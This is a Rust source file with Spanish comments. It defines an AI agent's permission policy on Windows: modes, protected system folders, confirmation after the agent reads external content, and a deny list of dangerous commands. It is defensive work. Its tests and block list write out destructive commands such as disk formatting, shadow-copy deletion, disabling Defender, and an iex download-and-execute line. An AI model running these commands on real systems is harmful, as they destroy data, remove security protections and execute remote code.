//! Qué puede hacer el agente sin preguntar, qué pide confirmación y qué nunca.

use std::path::{Component, Path, PathBuf};

use serde::{Deserialize, Serialize};

/// Modo de una conversación.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum Mode {
    /// Solo lee (archivos, web sin descargas, red de lectura). Lo demás se deniega.
    ReadOnly,
    /// Todo lo que cambia algo pide confirmación.
    #[default]
    Ask,
    /// Archivos y terminal sin preguntar dentro de las carpetas permitidas.
    Auto,
}

/// Qué hace una llamada.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Effect {
    /// Leer archivos.
    Read,
    /// Consultar la red sin cambiar nada (buscar, leer una página, ping, DNS, GET).
    NetRead,
    /// Crear o modificar archivos.
    Write,
    /// Borrar (a la Papelera).
    Delete,
    /// Ejecutar un comando local.
    Exec,
    /// Descargar a disco.
    Download,
    /// Petición de red que puede cambiar algo (POST, PUT, DELETE…).
    NetWrite,
    /// Comando remoto por SSH.
    Ssh,
    /// Arrancar o parar servicios.
    Service,
}

impl Effect {
    pub fn is_read(self) -> bool {
        matches!(self, Effect::Read | Effect::NetRead)
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case", tag = "kind", content = "reason")]
pub enum Decision {
    Allow,
    Ask(String),
    Deny(String),
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Policy {
    pub mode: Mode,
    /// Carpetas donde el modo Autónomo puede escribir y ejecutar (y donde leer
    /// no pregunta).
    pub allowed: Vec<PathBuf>,
}

/// Ruta absoluta y normalizada (sin `..`, con enlaces resueltos en la parte que
/// existe). Las rutas relativas se toman desde `base`.
pub fn normalize(p: &Path, base: Option<&Path>) -> PathBuf {
    let abs = if p.is_absolute() {
        p.to_path_buf()
    } else {
        base.map(|b| b.join(p)).unwrap_or_else(|| p.to_path_buf())
    };
    // Resuelve la parte que existe (enlaces incluidos) y añade el resto.
    let mut existing = abs.clone();
    let mut rest = Vec::new();
    while !existing.exists() {
        match (
            existing.file_name().map(|s| s.to_os_string()),
            existing.parent(),
        ) {
            (Some(n), Some(par)) => {
                rest.push(n);
                existing = par.to_path_buf();
            }
            _ => break,
        }
    }
    let mut out = std::fs::canonicalize(&existing).unwrap_or(existing);
    for n in rest.into_iter().rev() {
        out.push(n);
    }
    // Quita `.`/`..` que queden en la parte inexistente.
    let mut clean = PathBuf::new();
    for c in out.components() {
        match c {
            Component::ParentDir => {
                clean.pop();
            }
            Component::CurDir => {}
            c => clean.push(c),
        }
    }
    strip_verbatim(&clean)
}

/// `\\?\C:\x` → `C:\x` (lo que devuelve `canonicalize` en Windows).
fn strip_verbatim(p: &Path) -> PathBuf {
    let s = p.to_string_lossy();
    match s.strip_prefix(r"\\?\") {
        Some(r) if !r.starts_with("UNC") => PathBuf::from(r),
        _ => p.to_path_buf(),
    }
}

fn lower(p: &Path) -> String {
    p.to_string_lossy().to_lowercase().replace('/', "\\")
}

impl Policy {
    pub fn new(mode: Mode, allowed: &[PathBuf]) -> Self {
        Self {
            mode,
            allowed: allowed.iter().map(|p| normalize(p, None)).collect(),
        }
    }

    /// ¿Está `p` (ya normalizada) dentro de alguna carpeta permitida?
    pub fn inside(&self, p: &Path) -> bool {
        let lp = lower(p);
        self.allowed.iter().any(|a| {
            let la = lower(a);
            let la = la.trim_end_matches('\\');
            lp == la || lp.starts_with(&format!("{la}\\"))
        })
    }

    /// Decide una llamada: su efecto, las rutas que toca (normalizadas), el
    /// comando (si ejecuta) y si viene después de leer contenido externo.
    pub fn decide(
        &self,
        effect: Effect,
        paths: &[PathBuf],
        command: Option<&str>,
        after_external: bool,
    ) -> Decision {
        if let Some(c) = command
            && let Some(why) = banned(c)
        {
            return Decision::Deny(format!("comando prohibido: {why}"));
        }
        for p in paths {
            if let Some(why) = protected_path(p, effect) {
                return Decision::Deny(why);
            }
        }
        let all_inside = paths.iter().all(|p| self.inside(p));
        match self.mode {
            Mode::ReadOnly => match effect {
                Effect::NetRead => Decision::Allow,
                Effect::Read if all_inside => Decision::Allow,
                Effect::Read => Decision::Ask("lectura fuera de las carpetas permitidas".into()),
                _ => Decision::Deny("la conversación está en modo Solo lectura".into()),
            },
            Mode::Ask => match effect {
                Effect::NetRead => Decision::Allow,
                Effect::Read if all_inside && !paths.is_empty() => Decision::Allow,
                Effect::Read => Decision::Ask("lectura fuera de las carpetas permitidas".into()),
                _ => Decision::Ask(ask_reason(effect).into()),
            },
            Mode::Auto => {
                if effect.is_read() {
                    return if effect == Effect::Read && !all_inside {
                        Decision::Ask("lectura fuera de las carpetas permitidas".into())
                    } else {
                        Decision::Allow
                    };
                }
                if after_external {
                    return Decision::Ask(
                        "propuesta después de leer contenido externo (web o archivos): se confirma siempre".into(),
                    );
                }
                let cmd_paths_ok = command.is_none_or(|c| {
                    command_paths(c)
                        .iter()
                        .all(|p| self.inside(&normalize(p, None)))
                });
                match effect {
                    Effect::Write | Effect::Delete | Effect::Exec
                        if all_inside && !paths.is_empty() && cmd_paths_ok =>
                    {
                        Decision::Allow
                    }
                    Effect::Write | Effect::Delete | Effect::Exec => {
                        Decision::Ask("fuera de las carpetas permitidas".into())
                    }
                    _ => Decision::Ask(ask_reason(effect).into()),
                }
            }
        }
    }
}

fn ask_reason(e: Effect) -> &'static str {
    match e {
        Effect::Write => "modifica archivos",
        Effect::Delete => "borra (a la Papelera)",
        Effect::Exec => "ejecuta un comando",
        Effect::Download => "descarga un archivo",
        Effect::NetWrite => "petición de red que puede cambiar algo",
        Effect::Ssh => "comando en otro equipo por SSH",
        Effect::Service => "arranca o para un servicio",
        Effect::Read | Effect::NetRead => "lectura",
    }
}

/// Rutas absolutas de Windows que aparecen en un comando (`C:\…`).
pub fn command_paths(c: &str) -> Vec<PathBuf> {
    let b = c.as_bytes();
    let mut out = Vec::new();
    let mut i = 0;
    while i + 2 < b.len() {
        if b[i].is_ascii_alphabetic()
            && b[i + 1] == b':'
            && (b[i + 2] == b'\\' || b[i + 2] == b'/')
            && (i == 0 || !b[i - 1].is_ascii_alphanumeric())
        {
            let start = i;
            let mut j = i + 3;
            while j < b.len() && !b" \t\"'|;&<>,)\r\n`".contains(&b[j]) {
                j += 1;
            }
            out.push(PathBuf::from(&c[start..j]));
            i = j;
        } else {
            i += 1;
        }
    }
    out
}

/// Rutas que nunca se escriben ni se borran.
fn protected_path(p: &Path, effect: Effect) -> Option<String> {
    if !matches!(effect, Effect::Write | Effect::Delete) {
        return None;
    }
    let l = lower(p);
    let root = p.parent().is_none() || l.len() <= 3;
    let sys = [
        "c:\\windows",
        "c:\\program files",
        "c:\\program files (x86)",
        "c:\\programdata\\microsoft",
    ]
    .iter()
    .any(|s| l == *s || l.starts_with(&format!("{s}\\")));
    if root || sys {
        return Some(format!(
            "{} es una carpeta del sistema: no se modifica",
            p.display()
        ));
    }
    None
}

/// Comandos que se deniegan siempre (también en modo Autónomo y confirmando).
/// Devuelve el motivo.
pub fn banned(cmd: &str) -> Option<&'static str> {
    let c = cmd
        .to_lowercase()
        .replace('\n', ";")
        .replace(['\r', '\t'], " ");
    let words: Vec<&str> = c
        .split(|ch: char| ch.is_whitespace() || ";|&()`{}".contains(ch))
        .filter(|w| !w.is_empty())
        .map(|w| w.trim_matches(|ch| ch == '"' || ch == '\''))
        .collect();
    // Programas en posición de comando: primera palabra de cada tramo
    // (separado por ; | & o saltos de línea), sin ruta ni «.exe».
    let heads: Vec<String> = c
        .split([';', '|', '&', '(', ')', '{', '}'])
        .filter_map(|seg| seg.split_whitespace().next())
        .map(|w| {
            let w = w.trim_matches(|ch| ch == '"' || ch == '\'' || ch == '`');
            let w = w.rsplit(['\\', '/']).next().unwrap_or(w);
            w.strip_suffix(".exe").unwrap_or(w).to_string()
        })
        .collect();
    let has = |w: &str| heads.iter().any(|x| x == w);
    let seq = |a: &str, b: &str| {
        words
            .windows(2)
            .any(|p| (p[0] == a || p[0] == format!("{a}.exe")) && p[1].starts_with(b))
    };
    if has("format") || has("format-volume") || has("clear-disk") || has("initialize-disk") {
        return Some("formatear discos");
    }
    if has("diskpart") {
        return Some("diskpart");
    }
    if has("bcdedit") || has("bcdboot") {
        return Some("cambiar el arranque");
    }
    if seq("vssadmin", "delete") || seq("wbadmin", "delete") || seq("vssadmin", "resize") {
        return Some("borrar instantáneas o copias de seguridad");
    }
    if seq("cipher", "/w") {
        return Some("borrado seguro de espacio libre");
    }
    if (seq("reg", "delete") || has("remove-item") || has("ri") || has("del") || has("rm"))
        && (c.contains("hklm") || c.contains("hkey_local_machine"))
    {
        return Some("borrar claves de HKLM");
    }
    if has("shutdown") || has("stop-computer") || has("restart-computer") {
        return Some("apagar o reiniciar el equipo");
    }
    if c.contains("set-mppreference") && c.contains("disable") {
        return Some("desactivar Microsoft Defender");
    }
    if c.contains("advfirewall") && c.contains("state off") {
        return Some("desactivar el cortafuegos");
    }
    if (has("takeown") || has("icacls")) && (c.contains("c:\\windows") || c.contains(" /r")) {
        return Some("cambiar permisos del sistema");
    }
    if (has("remove-item") || has("rm") || has("rd") || has("rmdir") || has("del") || has("erase"))
        && words.iter().any(|w| {
            let w = w.trim_end_matches(['\\', '/', '*']);
            (w.len() == 2 && w.ends_with(':'))
                || w == "c:\\windows"
                || w == "$env:systemroot"
                || w == "c:\\users"
        })
    {
        return Some("borrar una unidad entera o carpetas del sistema");
    }
    None
}

/// Comandos que esconden lo que hacen: nunca se ejecutan sin confirmación.
pub fn opaque(cmd: &str) -> bool {
    let c = cmd.to_lowercase();
    c.contains("-encodedcommand")
        || c.split_whitespace()
            .any(|w| w == "-enc" || w == "-e" || w == "-ec")
        || c.contains("iex")
        || c.contains("invoke-expression")
        || c.contains("frombase64string")
        || c.contains("downloadstring")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn banned_commands() {
        for c in [
            "format D: /q",
            "diskpart",
            "bcdedit /set {current} safeboot minimal",
            "vssadmin delete shadows /all",
            "reg delete HKLM\\SOFTWARE\\X /f",
            "Remove-Item -Recurse -Force C:\\",
            "rm -r -fo C:/",
            "Stop-Computer",
            "shutdown /s /t 0",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "netsh advfirewall set allprofiles state off",
            "C:\\Windows\\System32\\diskpart.exe",
            "Format-Volume -DriveLetter E",
        ] {
            assert!(banned(c).is_some(), "{c}");
        }
        for c in [
            "Get-ChildItem C:\\Users\\J\\x",
            "dir",
            "git status",
            "python -c \"print(1)\"",
            "Remove-Item .\\tmp.txt",
            "echo format",
            "reg query HKLM\\SOFTWARE",
        ] {
            assert!(banned(c).is_none(), "{c}");
        }
        assert!(opaque("powershell -EncodedCommand AAAA"));
        assert!(opaque("iex (iwr http://x)"));
        assert!(!opaque("Get-Process"));
    }

    #[test]
    #[cfg_attr(not(windows), ignore = "usa rutas o programas de Windows")]
    fn modes_and_folders() {
        let d = tempfile::tempdir().unwrap();
        let ok = d.path().join("a.txt");
        let out = std::env::temp_dir().join("fuera-llmcc.txt");
        let ro = Policy::new(Mode::ReadOnly, &[d.path().to_path_buf()]);
        let ask = Policy::new(Mode::Ask, &[d.path().to_path_buf()]);
        let auto = Policy::new(Mode::Auto, &[d.path().to_path_buf()]);
        let okn = normalize(&ok, None);
        let outn = normalize(&out, None);
        let ok1 = vec![okn.clone()];
        let out1 = vec![outn.clone()];
        assert_eq!(ro.decide(Effect::Read, &ok1, None, false), Decision::Allow);
        assert!(matches!(
            ro.decide(Effect::Write, &ok1, None, false),
            Decision::Deny(_)
        ));
        assert!(matches!(
            ask.decide(Effect::Write, &ok1, None, false),
            Decision::Ask(_)
        ));
        assert_eq!(
            ask.decide(Effect::NetRead, &[], None, false),
            Decision::Allow
        );
        assert_eq!(
            auto.decide(Effect::Write, &ok1, None, false),
            Decision::Allow
        );
        assert!(matches!(
            auto.decide(Effect::Write, &out1, None, false),
            Decision::Ask(_)
        ));
        // Tras leer contenido externo, Autónomo también pregunta.
        assert!(matches!(
            auto.decide(Effect::Write, &ok1, None, true),
            Decision::Ask(_)
        ));
        // Comando en la carpeta, pero que nombra una ruta de fuera.
        let cmd = format!("Copy-Item x {}", out.display());
        assert!(matches!(
            auto.decide(Effect::Exec, &ok1, Some(&cmd), false),
            Decision::Ask(_)
        ));
        assert_eq!(
            auto.decide(Effect::Exec, &ok1, Some("dir"), false),
            Decision::Allow
        );
        // Prohibidos siempre, y carpetas del sistema intocables.
        assert!(matches!(
            auto.decide(Effect::Exec, &ok1, Some("diskpart"), false),
            Decision::Deny(_)
        ));
        assert!(matches!(
            ask.decide(
                Effect::Delete,
                &[PathBuf::from("C:\\Windows\\System32\\x.dll")],
                None,
                false
            ),
            Decision::Deny(_)
        ));
        // `..` no escapa de la carpeta.
        let tricky = normalize(
            &d.path().join("sub").join("..").join("..").join("x.txt"),
            None,
        );
        assert!(!auto.inside(&tricky));
    }

    #[test]
    fn paths_in_commands() {
        let p = command_paths("copy \"C:\\a b\\x.txt\" D:/y; type c:\\z");
        assert_eq!(p.len(), 3);
        assert_eq!(p[1], PathBuf::from("D:/y"));
    }
}
